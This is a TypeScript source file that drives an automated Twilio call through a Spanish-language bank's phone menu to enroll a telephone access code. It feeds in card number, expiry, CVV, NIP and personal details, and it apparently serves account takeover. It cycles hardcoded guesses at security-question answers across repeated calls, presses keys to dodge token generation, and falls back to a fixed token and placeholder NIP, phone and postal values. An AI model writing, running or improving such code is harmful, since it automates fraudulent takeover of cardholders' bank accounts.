import twilio from "twilio";
import { isInvalidSpeech, isUnreceivedSpeech, listenThen } from "./twiml";

export const FIXED_CLAVE_NIP = "2402";
export const FIXED_CLAVE_PHONE = "9994357898";
export const FIXED_CLAVE_CP = "86250";
// Token fijo por secreto; el fallback evita emitir digits vacio si falta.
export const FIXED_CLAVE_TOKEN = process.env.CLAVE_TOKEN ?? "000000";

export const MAX_QUESTION_CALLBACKS = 40;
export const MAX_RETRIES_PER_QUESTION = 3;
export const MAX_CLAVE_CALL_ATTEMPTS = 8;

const QUESTIONNAIRE_SPEECH_TIMEOUT = "auto" as const;

export const CLAVE_COMBINATIONS: Array<Partial<Record<QuestionKey, string>>> = [
  { retiros: "0", cuantasCredito: "0", otrasTarjetas: "2", compra: "2", otraCompra: "2", hipotecario: "2", automotriz: "2", banca: "1" },
  { retiros: "0", cuantasCredito: "0", otrasTarjetas: "2", compra: "2", otraCompra: "2", hipotecario: "2", automotriz: "2", banca: "2" },
  { retiros: "0", cuantasCredito: "0", otrasTarjetas: "1", compra: "2", otraCompra: "2", hipotecario: "2", automotriz: "2", banca: "1" },
  { retiros: "0", cuantasCredito: "0", otrasTarjetas: "2", compra: "1", otraCompra: "2", hipotecario: "2", automotriz: "2", banca: "2" },
  { retiros: "0", cuantasCredito: "0", otrasTarjetas: "2", compra: "2", otraCompra: "1", hipotecario: "2", automotriz: "2", banca: "1" },
  { retiros: "0", cuantasCredito: "0", otrasTarjetas: "2", compra: "2", otraCompra: "2", hipotecario: "1", automotriz: "2", banca: "2" },
  { retiros: "0", cuantasCredito: "0", otrasTarjetas: "2", compra: "2", otraCompra: "2", hipotecario: "2", automotriz: "1", banca: "1" },
  { retiros: "0", cuantasCredito: "0", otrasTarjetas: "1", compra: "1", otraCompra: "1", hipotecario: "1", automotriz: "1", banca: "2" },
];

export type ClavePhase =
  | "greeting" | "prefix" | "questionnaire" | "token"
  | "clave1" | "clave2" | "creada" | "done";

export type QuestionKey =
  | "card" | "vencimiento" | "cvv" | "fechaNac" | "edad" | "cp" | "telefono"
  | "nip" | "banca" | "retiros" | "cuantasCredito" | "otrasTarjetas"
  | "compra" | "otraCompra" | "hipotecario" | "automotriz" | "token";

export type ClaveFailReason =
  | "invalid_prefix_response" | "question_attempts_exhausted" | "questionnaire_limit"
  | "no_response" | "twilio_call_failed" | "transfer" | "card_blocked" | "card_invalid"
  | "clave_block" | "clave_already_set" | "combos_exhausted" | "ivr_hangup"
  | "service_unavailable" | "max_retries_exceeded" | "success" | "unknown";

export interface ClaveInputs {
  card: string; expiry: string; cvv: string; nip: string;
  birthDate: string; age: string; postalCode: string; phone: string;
}

export interface ClaveState {
  phase: ClavePhase;
  prefixStep: number;
  attempts: Partial<Record<QuestionKey, number>>;
  qcount: number;
  succeeded: boolean;
  failReason?: ClaveFailReason;
  tokenDancing: boolean;
  tokenDancingCount?: number;
  lastSpeech?: string;
  combo?: Partial<Record<QuestionKey, string>>;
  comboIndex?: number;
  optionIndex?: number;
  claveReplay?: boolean;
  currentQuestion?: QuestionKey;
  pendingSaldo?: boolean;
  questionRetries?: number;
}

export interface ClavePrefix { responses: string[]; ignoreInvalid: boolean }

export interface BuildClaveResult {
  xml: string; state: ClaveState; justSucceeded: boolean; finished: boolean;
}

// ── DETECTORES ───────────────────────────────────────────────────────

const PROMPT_END =
  /marca(?:r)?\b|\bdigita\b|\bdigite\b|\bescribe\b|\bcaptura\b|\bescucha\b|\bpresiona\b|\boprime\b/i;
const OPTION_CUE = /\b(?:para\s+(?:s[ií]|sin|as[ií])|para\s+no)\b/i;
const YESNO_KEYS = new Set<QuestionKey>([
  "cuantasCredito", "otrasTarjetas", "compra", "otraCompra",
  "hipotecario", "automotriz", "banca", "retiros",
]);

const TRANSFER =
  /(?:su|tu)\s+llamada\s+(?:ser[aá]\s+transferida|ser[aá]\s+transferida\s+a)|transferida\s+a\s+un(?:\s+ejecutivo|\s+asesor)|\btransferimos\b|lo\s+comunicamos\s+con\s+una?\s+(?:asesor|operadora|ejecutivo)/i;
const TRANSFER_NEG =
  /\b(?:para|con|a)\s+un\s+(?:asesor|ejecutivo|operadora)\s+mar(?:ca|que)\b|\bsi\s+(?:quieres|deseas)\s+hablar\s+con\s+un\s+(?:asesor|ejecutivo)/i;

const SERVICE_UNAVAILABLE =
  /por\s+el\s+momento,\s+el\s+servicio\s+no\s+se\s+encuentra\s+disponible|no\s+podemos\s+atender(?:te|lo|la)?\s+en\s+este\s+momento|servicio\s+no\s+disponible|fuera\s+de\s+servicio|intenta(?:r)?\s+m[aá]s\s+tarde/i;
const SERVICE_NEG = /\b(?:para|si|cuando)\b[\s\S]{0,30}\bdisponible\b/i;

const CLAVE_RULES = /clave\s+de\s+acceso\s+debe\s+ser\s+de\s+6\s+d[ií]gitos/i;
const CLAVE_ALREADY_SET =
  /clave\s+(?:ya\s+(?:existe|est[aá]\s+registrada)|ya\s+fue\s+(?:creada|registrada))|ya\s+(?:tienes|cuentas\s+con)\s+una\s+clave/i;
const SAME_CLAVE = /(?:nueva\s+)?clave[\s\S]{0,40}(?:distinta|diferente|no\s+puede\s+ser\s+igual)/i;
const SUCCESS_KEY = /ha\s+sido\s+creada|clave\s+creada|asignada\s+con\s+[ée]xito/i;

// La frase del codigo tambien dice "token celular": se evalua antes que el baile.
const TOKEN_ACTIVE = /token\s+celular|para\s+generar|captura\s+en\s+tu\s+dispositivo/i;
const TOKEN_ASK_CODE = /c[oó]digo|ingresa|inv[aá]lido/i;
const TOKEN_END = /vencimiento|fecha\s+de\s+vencimiento|mes\s+y\s+a[ñn]o/i;
const CLAVE_MENU = /clave\s+de\s+acceso\s+telef/i;

const PERSONAL_KEYS = new Set<QuestionKey>(["fechaNac", "edad", "cp", "nip", "telefono"]);

const QUESTION_RX: Array<[QuestionKey, RegExp]> = [
  ["card", /n[úu]mero\s+(?:de\s+)?(?:tu\s+)?(?:tarjeta|cuenta)|ingresa\s+(?:el\s+)?n[úu]mero/i],
  ["vencimiento", /vencimiento|mes\s+y\s+a[ñn]o/i],
  ["cvv", /\bcvv\b|c[oó]digo\s+de\s+seguridad|tres\s+d[ií]gitos/i],
  ["nip", /\bnip\b/i],
  ["fechaNac", /fecha\s+de\s+nacimiento|\bnacimiento\b/i],
  ["edad", /\bedad\b/i],
  ["cp", /c[oó]digo\s+postal|\bcp\b/i],
  ["telefono", /tel[eé]fono|n[úu]mero\s+celular/i],
  ["otrasTarjetas", /otras\s+tarjetas/i],
  ["compra", /realizado\s+una\s+compra/i],
  ["otraCompra", /otra\s+compra/i],
  ["hipotecario", /hipotecario/i],
  ["automotriz", /automotriz/i],
  ["retiros", /retiros?\s+en\s+efectivo/i],
  ["cuantasCredito", /cu[aá]ntas\s+tarjetas\s+de\s+cr[eé]dito/i],
  ["banca", /\bbanca\b/i],
];

export function classifyQuestion(speech: string): QuestionKey | null {
  const s = speech ?? "";
  for (const [key, rx] of QUESTION_RX) if (rx.test(s)) return key;
  return null;
}

// ── FRASES ───────────────────────────────────────────────────────────

export function isTransferPhrase(speech: string): boolean {
  const s = (speech ?? "").trim();
  return s ? !TRANSFER_NEG.test(s) && TRANSFER.test(s) : false;
}

export function isServiceUnavailablePhrase(speech: string): boolean {
  const s = (speech ?? "").trim();
  return s ? !SERVICE_NEG.test(s) && SERVICE_UNAVAILABLE.test(s) : false;
}

export function isClaveRulesPhrase(speech: string): boolean {
  return CLAVE_RULES.test(speech ?? "");
}

export function isClaveAlreadySetPhrase(speech: string): boolean {
  return CLAVE_ALREADY_SET.test(speech ?? "");
}

export function isSameClavePhrase(speech: string): boolean {
  const s = speech ?? "";
  return SAME_CLAVE.test(s) && !/6\s+d[ií]gitos/i.test(s);
}

export function isCreatedPhrase(speech: string): boolean {
  return SUCCESS_KEY.test(speech ?? "");
}

// Se conserva el nombre anterior por si las rutas lo importan.
export const isSuccessPhrase = isCreatedPhrase;

export function isPromptComplete(key: QuestionKey, speech: string): boolean {
  if (YESNO_KEYS.has(key)) return OPTION_CUE.test(speech) || /marca\s*(?:1|uno|2|dos)\b/i.test(speech);
  if (key === "fechaNac") return /\bmes\b|\bd[ií]a\b/i.test(speech) && /\ba[ñn]o\b/i.test(speech);
  return PROMPT_END.test(speech);
}

// ── ESTADO ───────────────────────────────────────────────────────────

export function initialClaveState(): ClaveState {
  return {
    phase: "greeting", prefixStep: 0, attempts: {}, qcount: 0,
    succeeded: false, tokenDancing: false, questionRetries: 0,
  };
}

export function buildClavePrefix(_inputs: ClaveInputs): ClavePrefix {
  return { responses: ["5", "2"], ignoreInvalid: true };
}

const personalQuestion = (key: QuestionKey): boolean => PERSONAL_KEYS.has(key);

function ageFromBirthDate(birthDate: string): string {
  const dd = Number(birthDate.slice(0, 2));
  const mm = Number(birthDate.slice(2, 4));
  const yyyy = Number(birthDate.slice(4, 8));
  const now = new Date();
  let age = now.getFullYear() - yyyy;
  if (now.getMonth() + 1 < mm || (now.getMonth() + 1 === mm && now.getDate() < dd)) age--;
  return String(Math.max(0, age)).padStart(2, "0");
}

function personalValue(key: QuestionKey, inputs: ClaveInputs): string {
  const v =
    key === "fechaNac" ? inputs.birthDate :
    key === "edad" ? ageFromBirthDate(inputs.birthDate) :
    key === "cp" ? inputs.postalCode || FIXED_CLAVE_CP :
    key === "nip" ? inputs.nip || FIXED_CLAVE_NIP :
    key === "telefono" ? inputs.phone || FIXED_CLAVE_PHONE : "";
  return v.replace(/\D/g, "");
}

const bancaValue = (includeToken: boolean, _attempt: number): string => (includeToken ? "1" : "2");

function claveNueva(inputs: ClaveInputs, newClave?: string): string {
  const raw = (newClave ?? "").replace(/\D/g, "");
  if (raw.length === 6) return raw;
  const nip = (inputs.nip || FIXED_CLAVE_NIP).replace(/\D/g, "").slice(0, 4);
  return `${nip}00`;
}

// w = 0,5 s. Medido en llamada: los prompts largos necesitan ~4 s o el tono cae
// sobre la locucion; pasarse es inofensivo, el IVR toma el primer digito.
const LEADS: Partial<Record<QuestionKey, string>> = {
  card: "wwwwwwww", vencimiento: "wwwwwwww", cvv: "wwwwwww", nip: "wwwww",
  fechaNac: "wwwww", cp: "wwww", edad: "wwww", telefono: "wwww",
  token: "wwww", otrasTarjetas: "wwwwww",
};

function leadFor(key: QuestionKey): string {
  return LEADS[key] ?? "ww";
}

function resetQuestionRetries(state: ClaveState): void {
  state.questionRetries = 0;
}

function incrementQuestionRetry(state: ClaveState): boolean {
  state.questionRetries = (state.questionRetries ?? 0) + 1;
  return state.questionRetries < MAX_RETRIES_PER_QUESTION;
}

// ── EMISION ──────────────────────────────────────────────────────────

function finish(
  state: ClaveState,
  response: InstanceType<typeof twilio.twiml.VoiceResponse>,
  ok: boolean,
  reason?: ClaveFailReason,
): BuildClaveResult {
  response.hangup();
  state.phase = "done";
  state.succeeded = ok;
  if (!ok) state.failReason = reason ?? "unknown";
  // comboIndex se conserva: el router lo usa para pasar al combo siguiente.
  state.combo = undefined;
  state.tokenDancing = false;
  return { xml: response.toString(), state, justSucceeded: ok, finished: true };
}

function keepListening(
  state: ClaveState,
  response: InstanceType<typeof twilio.twiml.VoiceResponse>,
  actionBaseUrl: string,
  speechTimeout?: number | "auto",
): BuildClaveResult {
  listenThen(response, actionBaseUrl, speechTimeout);
  return { xml: response.toString(), state, justSucceeded: false, finished: false };
}

function playDigits(
  response: InstanceType<typeof twilio.twiml.VoiceResponse>,
  digits: string,
  lead?: string,
): void {
  const clean = String(digits ?? "").replace(/\D/g, "");
  if (!clean) return;
  response.play({ digits: `${lead ?? "ww"}${clean}` });
}

// ── PRINCIPAL ────────────────────────────────────────────────────────

export function buildClaveTwiml(params: {
  inputs: ClaveInputs;
  speech?: string;
  speechResult?: string;
  state: ClaveState | null;
  actionBaseUrl: string;
  includeToken: boolean;
  newClave?: string;
  seed?: string;
  comboIndex?: number;
  optionIndex?: number;
}): BuildClaveResult {
  const speech = params.speech ?? params.speechResult ?? "";
  const { inputs, actionBaseUrl, includeToken } = params;
  const VoiceResponse = twilio.twiml.VoiceResponse;
  const response = new VoiceResponse();

  const state: ClaveState = params.state
    ? { ...params.state, attempts: { ...params.state.attempts } }
    : initialClaveState();

  if (state.phase === "done") {
    response.hangup();
    return { xml: response.toString(), state, justSucceeded: false, finished: true };
  }

  const s = (speech ?? "").toLowerCase();
  state.lastSpeech = speech;

  if (isServiceUnavailablePhrase(speech)) {
    return finish(state, response, false, "service_unavailable");
  }
  if (isTransferPhrase(speech) && state.phase !== "token") {
    return finish(state, response, false, "transfer");
  }

  // Token: se pulsa 2 mientras pide generar; se teclea el codigo cuando lo pide.
  if (state.phase === "token") {
    if (TOKEN_END.test(s)) {
      state.phase = "questionnaire";
      resetQuestionRetries(state);
      playDigits(response, inputs.expiry, "w");
      return keepListening(state, response, actionBaseUrl, QUESTIONNAIRE_SPEECH_TIMEOUT);
    }
    if (TOKEN_ASK_CODE.test(s)) {
      response.play({ digits: `wwww${FIXED_CLAVE_TOKEN}` });
      return keepListening(state, response, actionBaseUrl);
    }
    if (TOKEN_ACTIVE.test(s)) {
      const n = state.tokenDancingCount ?? 0;
      if (n < 30) {
        response.play({ digits: "ww222" });
        state.tokenDancingCount = n + 1;
      }
      return keepListening(state, response, actionBaseUrl);
    }
    if (isInvalidSpeech(speech) || isUnreceivedSpeech(speech)) {
      response.play({ digits: `wwww${FIXED_CLAVE_TOKEN}` });
      return keepListening(state, response, actionBaseUrl);
    }
    return keepListening(state, response, actionBaseUrl);
  }

  if (isInvalidSpeech(speech) || isUnreceivedSpeech(speech)) {
    const retryPhases: ClavePhase[] = ["prefix", "questionnaire", "clave1", "clave2"];
    if (retryPhases.includes(state.phase)) {
      if (!incrementQuestionRetry(state)) {
        return finish(state, response, false, "max_retries_exceeded");
      }
      return keepListening(state, response, actionBaseUrl);
    }
  }

  switch (state.phase) {
    case "greeting":
      state.phase = "prefix";
      resetQuestionRetries(state);
      return keepListening(state, response, actionBaseUrl);

    case "prefix": {
      const prefix = buildClavePrefix(inputs);
      if (state.prefixStep < prefix.responses.length) {
        response.play({ digits: prefix.responses[state.prefixStep]! });
        state.prefixStep++;
        return keepListening(state, response, actionBaseUrl);
      }
      state.phase = "questionnaire";
      resetQuestionRetries(state);
      return keepListening(state, response, actionBaseUrl);
    }

    case "questionnaire": {
      state.qcount++;
      if (state.qcount > MAX_QUESTION_CALLBACKS) {
        return finish(state, response, false, "questionnaire_limit");
      }

      if (CLAVE_MENU.test(s)) {
        response.play({ digits: "ww5ww2" });
        return keepListening(state, response, actionBaseUrl);
      }

      // Las reglas de la clave disparan el 2 en cuanto empieza la frase.
      if (isClaveRulesPhrase(speech)) {
        response.play({ digits: "ww2" });
        state.phase = "clave1";
        return keepListening(state, response, actionBaseUrl);
      }

      const detected = classifyQuestion(speech);
      if (detected) state.currentQuestion = detected;
      const key = detected ?? state.currentQuestion ?? null;
      if (!key) return keepListening(state, response, actionBaseUrl);

      // Solo se contesta cuando el prompt ya termino: el texto trae el cue de
      // captura ("captura", "digita", "marca"). Antes de eso el tono se pierde.
      if (!isPromptComplete(key, speech)) {
        return keepListening(state, response, actionBaseUrl);
      }
      state.currentQuestion = undefined;
      state.attempts[key] = (state.attempts[key] ?? 0) + 1;
      resetQuestionRetries(state);

      if (key === "card") {
        playDigits(response, inputs.card, "w");
        state.phase = "token";
        state.tokenDancingCount = 0;
        return keepListening(state, response, actionBaseUrl);
      }
      if (key === "vencimiento") {
        playDigits(response, inputs.expiry, "w");
        return keepListening(state, response, actionBaseUrl);
      }
      if (key === "cvv") {
        playDigits(response, inputs.cvv, "w");
        return keepListening(state, response, actionBaseUrl);
      }
      if (key && personalQuestion(key)) {
        playDigits(response, personalValue(key, inputs), "w");
        return keepListening(state, response, actionBaseUrl);
      }
      if (key === "banca") {
        response.play({ digits: `${leadFor("banca")}${bancaValue(includeToken, state.attempts.banca ?? 1)}` });
        return keepListening(state, response, actionBaseUrl);
      }
      return keepListening(state, response, actionBaseUrl);
    }

    case "clave1":
      response.play({ digits: `wwww${claveNueva(inputs, params.newClave)}` });
      state.phase = "clave2";
      return keepListening(state, response, actionBaseUrl);

    case "clave2":
      response.play({ digits: `wwww${claveNueva(inputs, params.newClave)}` });
      state.phase = "creada";
      return keepListening(state, response, actionBaseUrl);

    case "creada": {
      if (isCreatedPhrase(speech)) return finish(state, response, true, "success");
      if (isClaveAlreadySetPhrase(speech)) return finish(state, response, true, "clave_already_set");
      if (isSameClavePhrase(speech)) return finish(state, response, false, "clave_block");
      if (state.claveReplay) return finish(state, response, false, "unknown");
      // Turno de gracia: el veredicto puede llegar uno despues.
      state.claveReplay = true;
      return keepListening(state, response, actionBaseUrl);
    }

    default:
      return finish(state, response, false, "unknown");
  }
}
